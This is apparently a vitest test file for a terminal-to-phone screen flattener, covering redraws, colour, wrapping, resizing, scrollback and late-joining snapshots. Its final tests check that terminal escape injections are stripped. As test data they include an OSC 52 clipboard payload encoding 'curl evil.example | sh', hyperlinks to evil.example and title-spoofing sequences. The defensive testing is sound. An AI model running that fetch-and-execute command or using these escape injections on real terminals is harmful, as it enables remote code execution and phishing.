// The bugs these pin came off a real phone: a paired device showed a screen of
// "Compacting conversation..." repeated sixty times, and prose arrived with its
// spaces and some of its letters missing. Both are the same defect -- the phone
// treated a cursor-addressed redraw as append-only scrollback -- so both are
// tested against the byte sequences that actually produce them.
//
// Almost every test accumulates through `apply`, because the thing worth
// asserting is what a person ends up looking at, not the shape of the message
// that got it there.

import { describe, it, expect } from 'vitest'

import { ScreenFlattener, type FlatEdit } from '../../src/main/remoteBridge/screenFlattener'
import type { TerminalSize } from '../../src/main/remoteBridge/protocol'

/** How Claude Code draws one frame of its status line: return to column zero,
 *  erase what is there, write the frame. Ten times a second, in place. */
function frame(text: string): string {
  return `\r\x1b[2K${text}`
}

/** Apply an edit the way the phone does. */
function apply(view: string, edit: FlatEdit | null): string {
  if (edit === null) return view
  return view.slice(0, edit.replaceFrom) + edit.text
}

/** `n` numbered lines, each terminated. Written as one batch because xterm
 *  resolves a write callback off a timer, so a test that awaits per line spends
 *  its whole budget in the scheduler rather than in the code under test. */
function lines(prefix: string, n: number, suffix = '', from = 0): string {
  let out = ''
  for (let i = from; i < from + n; i += 1) {
    out += suffix === '' ? `${prefix} ${i}\r\n` : `${prefix} ${i} ${suffix}\r\n`
  }
  return out
}

/** Strip colour, for the assertions that are about layout rather than style. */
function plain(text: string): string {
  return text.replace(/\x1b\[[0-9;]*m/g, '')
}

/** A view accumulated the way the phone accumulates one. */
class Phone {
  view = ''
  constructor(private readonly flat: ScreenFlattener) {}
  async feed(raw: string, size?: TerminalSize, terminalId = 't1'): Promise<FlatEdit | null> {
    const edit = await this.flat.feed(terminalId, raw, size)
    this.view = apply(this.view, edit)
    return edit
  }
  get text(): string {
    return plain(this.view)
  }
}

describe('flattening a redrawn status line', () => {
  it('keeps one line where the raw stream has sixty frames', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    for (let i = 1; i <= 60; i += 1) await phone.feed(frame(`Compacting conversation... (${i}s)`))

    // The reported symptom, stated as an assertion: the phrase appears once.
    expect(phone.text.split('Compacting conversation').length - 1).toBe(1)
    expect(phone.text).toBe('Compacting conversation... (60s)')
  })

  it('leaves finished lines alone while the line below them redraws', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await phone.feed('ok, running the tests\r\n')
    await phone.feed(frame('Thinking... (1s)'))
    await phone.feed(frame('Thinking... (2s)'))

    expect(phone.text).toBe('ok, running the tests\nThinking... (2s)')
  })

  it('reports no edit when a frame repaints the same thing', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', frame('Thinking...'))
    // A spinner that has not changed is not news, and sending it would spend a
    // relay frame to tell the phone nothing.
    expect(await flat.feed('t1', frame('Thinking...'))).toBeNull()
  })

  it('sends only the part of the frame that moved', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', frame('Thinking... (9s)'))
    const edit = await flat.feed('t1', frame('Thinking... (10s)'))
    // The whole point of the diff: a ticking counter costs a few bytes a second
    // over the relay, not a screenful.
    expect(plain(edit?.text ?? '')).toBe('10s)')
  })
})

describe('flattening a differential repaint', () => {
  it('keeps the spaces a cursor move stands in for', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    // Ink positions with cursor-forward instead of painting runs of spaces.
    // Dropping those moves is what turned "that cleared on its own" into
    // "thatclearedonitsown" on the phone.
    await phone.feed('that\x1b[1Ccleared\x1b[1Con\x1b[1Cits\x1b[1Cown')
    expect(phone.text).toBe('that cleared on its own')
  })

  it('keeps letters a repaint skips over because they are already right', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await phone.feed('propagation')
    // A differential repaint rewrites only what changed and steps over the rest.
    // Here it returns to column 0 and re-paints just the first four cells; the
    // remaining letters survive because the grid still holds them.
    await phone.feed('\rprop')
    expect(phone.text).toBe('propagation')
  })

  it('follows a repaint that moves back up a line', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await phone.feed('first draft\r\nsecond line\r\n')
    // Cursor up two, column one, overwrite: the sequence Ink uses to correct a
    // line it has already drawn. An append-only view shows both versions.
    await phone.feed('\x1b[2A\x1b[G\x1b[2Kfinal draft')
    expect(phone.text).toBe('final draft\nsecond line')
  })
})

describe('what the phone is told to do with an edit', () => {
  it('appends without rewriting when output only grows', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', 'first line\r\n')
    const edit = await flat.feed('t1', 'second line\r\n')
    // Append-only output must stay append-only, or every ordinary command would
    // pay the cost of the mechanism that exists for redraws. The line break
    // rides along in the appended text: the first line is not terminated until
    // something follows it, because until then it is still the line the cursor
    // is on and still open to being rewritten.
    expect(edit?.replaceFrom).toBe('first line'.length)
    expect(plain(edit?.text ?? '')).toBe('\nsecond line')
    expect(plain(apply('first line', edit))).toBe('first line\nsecond line')
  })

  it('does not pad the phone with the emulator blank rows', async () => {
    const flat = new ScreenFlattener(80, 24)
    const edit = await flat.feed('t1', 'hello\r\n')
    // The grid is always a full rectangle. Sending its blank remainder would put
    // twenty-three empty lines on the phone after every command.
    expect(plain(edit?.text ?? '')).toBe('hello')
  })

  it('keeps a blank line that has something under it', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    // Only the trailing blank rows are the grid's padding. A blank line between
    // two paragraphs is content, and dropping it would reflow the output.
    await phone.feed('one\r\n\r\nthree\r\n')
    expect(phone.text).toBe('one\n\nthree')
  })

  it('keeps terminals apart', async () => {
    const flat = new ScreenFlattener(80, 24)
    const a = await flat.feed('t1', 'in one')
    const b = await flat.feed('t2', 'in two')
    expect(plain(a?.text ?? '')).toBe('in one')
    // A second terminal starts its own stream at zero rather than continuing
    // the first one's offsets.
    expect(b?.replaceFrom).toBe(0)
    expect(plain(b?.text ?? '')).toBe('in two')
  })

  it('starts a forgotten terminal over from zero', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', 'output that is quite long')
    flat.forget('t1')
    const edit = await flat.feed('t1', 'fresh')
    expect(edit?.replaceFrom).toBe(0)
    expect(plain(edit?.text ?? '')).toBe('fresh')
  })

  it('drops every emulator at once when the bridge goes away', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', 'one')
    await flat.feed('t2', 'two')
    flat.forgetAll()
    expect((await flat.feed('t1', 'again'))?.replaceFrom).toBe(0)
    expect((await flat.feed('t2', 'again'))?.replaceFrom).toBe(0)
  })

  it('shrugs at being told to forget a terminal it never had', () => {
    const flat = new ScreenFlattener(80, 24)
    expect(() => flat.forget('never-existed')).not.toThrow()
  })

  it('says nothing about an empty write', async () => {
    const flat = new ScreenFlattener(80, 24)
    // A zero-length read happens whenever the pump wakes with nothing to carry.
    expect(await flat.feed('t1', '')).toBeNull()
  })
})

describe('colour survives the flattening', () => {
  it('keeps the sixteen-colour palette the phone already renders', async () => {
    const flat = new ScreenFlattener(80, 24)
    const edit = await flat.feed('t1', '\x1b[31;41mred\x1b[0m plain')
    // Palette entries leave as 38;5;n / 48;5;n, which is the one indexed form
    // the phone's renderer understands. Losing colour here would trade the
    // reported bug for a duller one.
    expect(edit?.text).toContain('\x1b[0;38;5;1;48;5;1m')
    expect(edit?.text).toContain('red')
    expect(edit?.text).toContain('plain')
    expect(plain(edit?.text ?? '')).toBe('red plain')
  })

  it('keeps true colour and the text attributes', async () => {
    const flat = new ScreenFlattener(80, 24)
    const edit = await flat.feed(
      't1',
      '\x1b[1;2;3;4;7;38;2;10;20;30;48;2;40;50;60mstyled\x1b[0m',
    )
    expect(edit?.text).toContain('\x1b[0;1;2;3;4;7;38;2;10;20;30;48;2;40;50;60m')
    expect(plain(edit?.text ?? '')).toBe('styled')
  })

  it('closes a colour run so it cannot bleed into the next line', async () => {
    const flat = new ScreenFlattener(80, 24)
    const edit = await flat.feed('t1', '\x1b[32mgreen')
    expect(edit?.text.endsWith('\x1b[0m')).toBe(true)
  })

  it('keeps a painted background that runs to the end of the line', async () => {
    const flat = new ScreenFlattener(20, 6)
    const edit = await flat.feed('t1', '\x1b[44mbar\x1b[K\x1b[0m\r\ntext')
    // Trailing cells are usually the grid's blank padding and get trimmed, but
    // a cell with a background set is painted -- trimming it would cut a
    // status bar off at its last letter.
    expect(plain(edit?.text ?? '')).toBe('bar                 \ntext')
  })

  it('emits a double-width glyph once, not once per cell', async () => {
    const flat = new ScreenFlattener(20, 6)
    const edit = await flat.feed('t1', '你好 ok')
    expect(plain(edit?.text ?? '')).toBe('你好 ok')
  })
})

describe('lines longer than the emulator is wide', () => {
  it('breaks where the terminal broke, not where the phone would', async () => {
    const flat = new ScreenFlattener(20, 6)
    const long = 'abcdefghijklmnopqrstuvwxyz0123456789'
    const edit = await flat.feed('t1', long)
    // Grid rows, not logical lines. Rejoining the wrap here would leave the
    // phone free to re-wrap at its own much narrower width -- fine for `ls`
    // output, and the reason a desktop-width box border used to arrive as three
    // ragged rows per side.
    expect(plain(edit?.text ?? '')).toBe('abcdefghijklmnopqrst\nuvwxyz0123456789')
  })

  it('settles a wrapped continuation as its own row', async () => {
    const phone = new Phone(new ScreenFlattener(20, 4))
    const long = 'wrapped-line-that-keeps-going-past-the-edge'
    await phone.feed(`${long}\r\n`)
    for (let i = 0; i < 6; i += 1) await phone.feed(`filler ${i}\r\n`)
    // Scrolled past, so settled forever -- and settled exactly as the terminal
    // laid it out, three rows of twenty columns.
    const rows = (long.match(/.{1,20}/g) ?? []).join('\n')
    expect(phone.text.startsWith(`${rows}\nfiller 0`)).toBe(true)
  })
})

describe('the geometry main reports', () => {
  it('builds the emulator at the real size the first time it hears one', async () => {
    // The constructor default is a fallback; a terminal 40 columns wide must
    // wrap at 40 even on the very first slice, because that first slice may
    // already be a full TUI frame.
    const flat = new ScreenFlattener(120, 30)
    const edit = await flat.feed('t1', 'x'.repeat(45), { cols: 40, rows: 10 })
    expect(plain(edit?.text ?? '')).toBe(`${'x'.repeat(40)}\n${'x'.repeat(5)}`)
  })

  it('adopts a resize, keeping what had already settled', async () => {
    const phone = new Phone(new ScreenFlattener(120, 30))
    await phone.feed('first line\r\n', { cols: 40, rows: 4 })
    await phone.feed('y'.repeat(30), { cols: 20, rows: 4 })
    // The already-sent line is untouched -- it is permanent by definition -- and
    // the new bytes wrap at the NEW width, which is where the desktop wrapped
    // them too.
    expect(phone.text).toBe(`first line\n${'y'.repeat(20)}\n${'y'.repeat(10)}`)
  })

  it('rejoins a wrapped row the cursor is not on before replaying it into a wider grid', async () => {
    // The break exists only because of the OLD width. Replaying it verbatim
    // would freeze it into a grid that no longer has it, leaving the phone with
    // a hard break the desktop does not show -- and the cursor has to survive
    // the reflow too, or the next byte lands in the wrong cell.
    const phone = new Phone(new ScreenFlattener(20, 6))
    const long = 'wrapped-line-that-keeps-going-past-the-edge'
    await phone.feed(`${long}\r\n$ `)
    expect(phone.text).toBe([long.slice(0, 20), long.slice(20, 40), long.slice(40), '$'].join('\n'))
    await phone.feed('!', { cols: 60, rows: 6 })
    expect(phone.text).toBe(`${long}\n$ !`)
  })

  it('leaves the wrapped row the cursor IS on as the desktop does when the grid widens', async () => {
    // This used to expect the line rejoined, and that was the flattener copying
    // a reflow the desktop does not do. xterm 5.5.0 skips the wrapped line that
    // holds the cursor when it reflows (Buffer._reflowLarger and _reflowSmaller:
    // "If these lines contain the cursor don't touch them, the program will
    // handle fixing up wrapped lines with the cursor"). The pane keeps the three
    // rows, the phone is a copy of the pane, and a line the pane does not show
    // is a garble -- so the split stays, and the next byte lands where the
    // cursor is: at the end of the third row.
    const phone = new Phone(new ScreenFlattener(20, 6))
    const long = 'wrapped-line-that-keeps-going-past-the-edge'
    await phone.feed(long)
    expect(phone.text).toBe([long.slice(0, 20), long.slice(20, 40), long.slice(40)].join('\n'))
    await phone.feed('!', { cols: 60, rows: 6 })
    expect(phone.text).toBe([long.slice(0, 20), long.slice(20, 40), `${long.slice(40)}!`].join('\n'))
  })

  it('ignores an implausible size rather than killing the emulator', async () => {
    // A pane mid-layout can report zero, and xterm throws on a zero dimension.
    // Holding the last known geometry beats losing the screen.
    const phone = new Phone(new ScreenFlattener(20, 6))
    await phone.feed('z'.repeat(25), { cols: 0, rows: 0 })
    expect(phone.text).toBe(`${'z'.repeat(20)}\n${'z'.repeat(5)}`)
  })

  it('does not rebuild when the size has not moved', async () => {
    const phone = new Phone(new ScreenFlattener(20, 6))
    await phone.feed('kept\r\n', { cols: 20, rows: 6 })
    await phone.feed('after', { cols: 20, rows: 6 })
    expect(phone.text).toBe('kept\nafter')
  })
})

describe('once output has scrolled past the viewport', () => {
  /** Enough lines to push the earliest ones well above the viewport. */
  async function scrollPastViewport(phone: Phone, count = 200): Promise<void> {
    await phone.feed(lines('line', count, 'of output here'))
  }

  it('still appends in the right place', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await scrollPastViewport(phone)
    await phone.feed('the newest line\r\n')
    expect(phone.text.endsWith('the newest line')).toBe(true)
    expect(phone.text).toContain('line 0 of output here')
    expect(phone.text).toContain('line 199 of output here')
  })

  it('still collapses a redraw in the right place', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await scrollPastViewport(phone)
    for (let i = 1; i <= 30; i += 1) await phone.feed(frame(`Compacting conversation... (${i}s)`))
    expect(phone.text.split('Compacting conversation').length - 1).toBe(1)
    expect(phone.text.endsWith('Compacting conversation... (30s)')).toBe(true)
    expect(phone.text).toContain('line 0 of output here')
  })

  it('never re-sends a line that has scrolled out of reach', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', lines('line', 200, 'of output here'))
    const edit = await flat.feed('t1', 'one more\r\n')
    // Settled history is sent once. An edit that reached back into it would put
    // the whole session on the wire every time a line scrolled.
    expect(plain(edit?.text ?? '')).toBe('\none more')
  })

  it('survives being rebuilt underneath a long-running terminal', async () => {
    // Small geometry keeps the test quick; the emulator recycles on line count,
    // which is independent of width.
    const phone = new Phone(new ScreenFlattener(40, 8))
    for (let batch = 0; batch < 21; batch += 1) await phone.feed(lines('line', 200, '', batch * 200))
    // Rebuilding replays the viewport into a fresh emulator, so a redraw that
    // lands after it still has the grid it is drawing on.
    await phone.feed(frame('Thinking... (1s)'))
    await phone.feed(frame('Thinking... (2s)'))
    expect(phone.text.endsWith('line 4199\nThinking... (2s)')).toBe(true)
    expect(phone.text).toContain('line 0\n')
    expect(phone.text.split('Thinking').length - 1).toBe(1)
  }, 60_000)

  it('settles as it goes through a batch far larger than one screen', async () => {
    // One write carrying more lines than a segment, which is the path that
    // splits the batch so nothing scrolls away unrecorded.
    const phone = new Phone(new ScreenFlattener(40, 8))
    await phone.feed(lines('bulk', 2500))
    expect(phone.text.startsWith('bulk 0\nbulk 1\n')).toBe(true)
    expect(phone.text.endsWith('bulk 2499')).toBe(true)
  }, 60_000)

  it('handles a batch that ends exactly on a segment boundary', async () => {
    const phone = new Phone(new ScreenFlattener(40, 8))
    // Exactly one segment's worth of newlines and not one character more, so
    // the loop yields the last piece and there is no remainder behind it.
    await phone.feed(lines('edge', 1000))
    expect(phone.text.endsWith('edge 999')).toBe(true)
  }, 60_000)
})

describe('when the terminal throws its own history away', () => {
  it('keeps the phone history the desktop just dropped', async () => {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await phone.feed(lines('line', 60))
    // `clear` erases the screen and the scrollback. The phone's copy is the
    // user's, not the desktop's: erasing what they scrolled back to read
    // because the desktop erased its own would be the more annoying bug.
    await phone.feed('\x1b[3J\x1b[2J\x1b[Hfresh start')
    expect(phone.text).toContain('line 0')
    expect(phone.text.endsWith('fresh start')).toBe(true)
    // What was ON the screen does go, because that is what clearing a screen
    // does and the phone is meant to show what the desktop shows. Only the
    // lines that had already scrolled above it are the phone's to keep.
    expect(phone.text).not.toContain('line 59')
    // And the history must not be replayed as new output on the way past.
    expect(phone.text.split('line 0\n').length - 1).toBe(1)
  })
})

describe('a full-screen program taking over', () => {
  it('replaces the screen while it runs and restores what was under it', async () => {
    const phone = new Phone(new ScreenFlattener(40, 6))
    await phone.feed('$ git log\r\n')
    // Enter the alternate screen, draw, leave it. Nothing drawn there is ever
    // final: it is a scratch grid that is discarded wholesale on exit.
    await phone.feed('\x1b[?1049h\x1b[2J\x1b[Hcommit abcdef\r\n(END)')
    expect(phone.text).toContain('commit abcdef')

    await phone.feed('\x1b[?1049l')
    // Back on the normal screen the pager's output is gone, and -- the part
    // that used to double -- the history under it is not re-appended.
    expect(phone.text).not.toContain('commit abcdef')
    expect(phone.text.split('$ git log').length - 1).toBe(1)
  })

  it('does not append the pager screen to the history behind it', async () => {
    const phone = new Phone(new ScreenFlattener(40, 6))
    await phone.feed(lines('before', 30))
    await phone.feed('\x1b[?1049h\x1b[2J\x1b[Hpager view')
    // Scrolling inside the alternate screen settles nothing, however long it
    // runs, because none of it survives the program exiting.
    await phone.feed(lines('pager row', 30))
    await phone.feed('\x1b[?1049l')
    expect(phone.text).not.toContain('pager row 29')
    expect(phone.text).toContain('before 29')
    expect(phone.text.split('before 0\n').length - 1).toBe(1)
  })
})

// A phone that opens a terminal somebody else is already watching has been sent
// none of it, and main has no reason to read that terminal again. `snapshot` is
// the screen for that phone: the end of what a phone watching from the start
// holds, in the same numbering, so every later edit applies to both alike.
describe('the screen for a phone that opens a terminal late', () => {
  /** The late phone's view is a suffix of the early phone's -- the same text at
   *  the same offsets -- and nothing on the early phone past it. */
  function expectSuffixOf(phone: Phone, snap: FlatEdit | null): void {
    expect(snap).not.toBeNull()
    expect(phone.view.slice(snap?.replaceFrom)).toBe(snap?.text)
  }

  it('has no screen for a terminal nothing was drawn for', () => {
    expect(new ScreenFlattener(80, 24).snapshot('t1')).toBeNull()
  })

  it('has an empty screen for a terminal that was read and had nothing in it', async () => {
    // Not the same answer as no screen at all. The next phone to open it has to
    // be told it is blank, not left showing what it held for it before.
    const flat = new ScreenFlattener(80, 24)
    expect(await flat.feed('t1', '')).toBeNull()
    expect(flat.snapshot('t1')).toEqual({ replaceFrom: 0, text: '' })
  })

  it('is everything so far while the output is short', async () => {
    const flat = new ScreenFlattener(80, 24)
    const phone = new Phone(flat)
    await phone.feed('$ npm test\r\n')
    await phone.feed(frame('Running... (1s)'))
    await phone.feed(frame('Running... (2s)'))
    expect(flat.snapshot('t1')).toEqual({ replaceFrom: 0, text: phone.view })
    expect(phone.text).toBe('$ npm test\nRunning... (2s)')
  })

  it('keeps a bounded tail of long history, cut on a row', async () => {
    const flat = new ScreenFlattener(80, 24)
    const phone = new Phone(flat)
    await phone.feed(lines('row', 2000, 'of output here'))
    const snap = flat.snapshot('t1')
    expectSuffixOf(phone, snap)
    // Bounded: the history alone is ~48,000 chars, and the tail keeps 32,768.
    expect(phone.view.length).toBeGreaterThan(40_000)
    expect(snap?.replaceFrom).toBeGreaterThan(0)
    expect(snap?.text.length).toBeLessThanOrEqual(32_768 + 80 * 24)
    // On a row: the late phone's first line is a whole line, not the back end
    // of one -- which could also be the back end of an escape sequence.
    expect(phone.view[(snap?.replaceFrom ?? 0) - 1]).toBe('\n')
    expect(plain(snap?.text ?? '')).toMatch(/^row \d+ of output here\n/)
    expect(plain(snap?.text ?? '').endsWith('row 1999 of output here')).toBe(true)
  }, 60_000)

  it('stays in step with the early phone through every kind of change', async () => {
    const flat = new ScreenFlattener(40, 8)
    const phone = new Phone(flat)
    const steps: Array<[string, TerminalSize?]> = [
      [lines('line', 1500)],
      [frame('Thinking... (1s)')],
      [frame('Thinking... (2s)')],
      ['\x1b[?1049h\x1b[2J\x1b[Hpager view'],
      ['\x1b[?1049l'],
      ['more\r\n', { cols: 60, rows: 10 }],
      ['\x1b[3J\x1b[2J\x1b[Hfresh start'],
      ['\x1b[2K\r'],
    ]
    for (const [raw, size] of steps) {
      await phone.feed(raw, size)
      expectSuffixOf(phone, flat.snapshot('t1'))
    }
  }, 60_000)

  it('keeps every later edit applicable to the late phone', async () => {
    const flat = new ScreenFlattener(40, 8)
    const early = new Phone(flat)
    await early.feed(lines('line', 1500))
    const snap = flat.snapshot('t1')
    let late = snap?.text ?? ''
    const at = snap?.replaceFrom ?? 0
    for (const raw of [frame('Thinking... (1s)'), 'done\r\n', lines('after', 30), '\x1b[A\x1b[2K']) {
      const edit = await early.feed(raw)
      // The late phone applies the same edit to its shorter copy. Offsets are
      // shared, so it lands in the same place.
      late = edit === null ? late : late.slice(0, edit.replaceFrom - at) + edit.text
    }
    expect(early.view.slice(at)).toBe(late)
  }, 60_000)

  it('is the screen from before a feed that is still in flight', async () => {
    // What a feed commits, it commits in one step once its bytes are through
    // the emulator. A snapshot taken before that is the screen the in-flight
    // feed's own edit is measured against, so applying that edit to it is right.
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', 'first')
    const pending = flat.feed('t1', frame('second'))
    const snap = flat.snapshot('t1')
    expect(snap).toEqual({ replaceFrom: 0, text: 'first' })
    expect(apply(snap?.text ?? '', await pending)).toBe('second')
    expect(flat.snapshot('t1')).toEqual({ replaceFrom: 0, text: 'second' })
  })

  it('leaves the tail empty rather than cut a row longer than the whole budget', async () => {
    // Every cell a different colour from the one before, so the row encodes to
    // about 36,000 chars -- more than the tail may hold on its own.
    const flat = new ScreenFlattener(3000, 2)
    const phone = new Phone(flat)
    await phone.feed(`${'\x1b[31mx\x1b[32mx'.repeat(1500)}\x1b[0m\r\n\r\n`)
    expect(phone.view.length).toBeGreaterThan(32_768)
    expect(flat.snapshot('t1')).toEqual({ replaceFrom: phone.view.length, text: '' })
  }, 60_000)

  it('has no screen once the terminal is forgotten', async () => {
    const flat = new ScreenFlattener(80, 24)
    await flat.feed('t1', 'something')
    flat.forget('t1')
    expect(flat.snapshot('t1')).toBeNull()
  })
})

// A paired browser draws this text in a real terminal emulator, and a browser is a
// less trusted place to put it than the desktop. What leaves the flattener is text
// plus SGR colour and nothing else, so a program (or a file someone `cat`s) cannot
// reach through it with a clipboard write, a link or a window title.
describe('what a paired screen can never carry', () => {
  const BEL = '\x07'
  const ST = '\x1b\\'

  async function flattened(raw: string): Promise<string> {
    const phone = new Phone(new ScreenFlattener(80, 24))
    await phone.feed(raw)
    return phone.view
  }

  /** The text a person reads: colour and line breaks aside. */
  function text(view: string): string {
    return plain(view).replace(/[\r\n]+/g, '')
  }

  /** Nothing but printable text, line breaks and SGR colour (ESC [ ... m). */
  function onlyTextAndColour(view: string): boolean {
    return !/\x1b(?!\[[0-9;]*m)|[\x00-\x08\x0b\x0c\x0e-\x1a\x1c-\x1f\x7f\x9b\x9d]/.test(view.replace(/\r\n|\n|\r/g, ''))
  }

  it('removes an OSC 52 clipboard write, ended by BEL or by ST', async () => {
    const payload = Buffer.from('curl evil.example | sh').toString('base64')
    const view = await flattened(`before\x1b]52;c;${payload}${BEL}middle\x1b]52;p;${payload}${ST}after\r\n`)
    expect(text(view)).toBe('beforemiddleafter')
    expect(view).not.toContain(payload)
    expect(onlyTextAndColour(view)).toBe(true)
  })

  it('removes OSC 8 hyperlinks and keeps the visible text', async () => {
    const view = await flattened(`see \x1b]8;;https://evil.example/login${ST}the docs\x1b]8;;${ST} now\r\n`)
    expect(text(view)).toBe('see the docs now')
    expect(view).not.toContain('evil.example')
    expect(onlyTextAndColour(view)).toBe(true)
  })

  it('removes window and icon title sequences, and the title report requests', async () => {
    const view = await flattened(
      `a\x1b]0;pwned title${BEL}b\x1b]1;icon${BEL}c\x1b]2;another${ST}d\x1b[21te\x1b[22;0tf\x1b[>0tg\r\n`,
    )
    expect(text(view)).toBe('abcdefg')
    expect(view).not.toContain('title')
    expect(onlyTextAndColour(view)).toBe(true)
  })

  it('removes device-control and application-command strings too, and keeps colour', async () => {
    const view = await flattened(`x\x1bP1$r${'q'.repeat(20)}${ST}y\x1b_Gf=24;AAAA${ST}z\x1b[31mred\x1b[0m\r\n`)
    expect(text(view)).toBe('xyzred')
    // The flattener writes red as palette colour 1 (ESC [ 0 ; 38 ; 5 ; 1 m), not as ESC [ 31 m.
    expect(view).toContain('38;5;1')
    expect(onlyTextAndColour(view)).toBe(true)
  })
})
